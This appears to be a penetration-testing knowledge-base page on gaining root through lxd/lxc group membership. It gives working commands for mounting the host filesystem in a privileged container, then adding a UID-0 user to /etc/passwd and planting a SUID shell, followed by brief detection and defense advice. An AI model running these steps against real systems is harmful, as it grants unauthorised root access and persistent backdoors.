# LXD/LXC Group Privilege Escalation

**Membership of the `lxd` (or `lxc`) group is effectively root: the group grants full control of the LXD container manager, and a container can be told to mount the host's root filesystem read-write.** No exploit or CVE is needed — this is a design-level privilege equivalence, and it appears constantly on CTF boxes and real systems where an admin added a user to `lxd` "for convenience." Once you can talk to the LXD daemon you launch a tiny privileged container that bind-mounts `/` from the host and read/write the host as root from inside it.

## Confirm the group

```bash
id | grep -o 'lxd\|lxc'
getent group lxd lxc
```

## Exploitation

Initialise LXD (defaults are fine), import a minimal image, then launch a **privileged** container with the host disk mounted:

```bash
# untested - on the target as an lxd-group member
lxd init --auto

# build/import a tiny Alpine image (build offline with distrobuilder, or use a hosted one)
lxc image import ./alpine.tar.gz --alias privesc

# privileged container with the HOST root filesystem bind-mounted at /mnt/root
lxc init privesc r00t -c security.privileged=true
lxc config device add r00t host-root disk source=/ path=/mnt/root recursive=true
lxc start r00t
lxc exec r00t /bin/sh
```

Inside the container you now have the host's `/` at `/mnt/root`, owned by root — read secrets, add a user, or plant a SUID shell:

```bash
# inside the container
echo 'root2:$1$xyz$...:0:0:root:/root:/bin/bash' >> /mnt/root/etc/passwd
cp /bin/bash /mnt/root/tmp/rootbash && chmod 4755 /mnt/root/tmp/rootbash
```

Then on the host, `/tmp/rootbash -p` gives a root shell. The same pattern applies to the `lxc` group / `lxc-*` tooling.

## Detection and defenses

- **Detection:** creation of privileged containers with host bind-mounts, `lxd`/`lxc` group changes, new SUID files in `/tmp`.
- **Defenses:** treat `lxd`/`lxc` group membership as **root-equivalent** — grant it only to admins; avoid privileged containers; use LXD projects/restrictions to limit device passthrough.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [Container and Docker Escape](Container-and-Docker-Escape.md) — the Docker-group and container-escape equivalent
- [Namespace and Unshare Escape](Namespace-and-Unshare-Escape.md) — lower-level container-escape primitives
- [Linux User Details](Linux-User-Details.md) — enumerate group membership
- [Critical Linux System File Permissions](Permissions-in-Linux/Critical-Linux-System-File-Permissions.md) — writing host /etc/passwd from the container
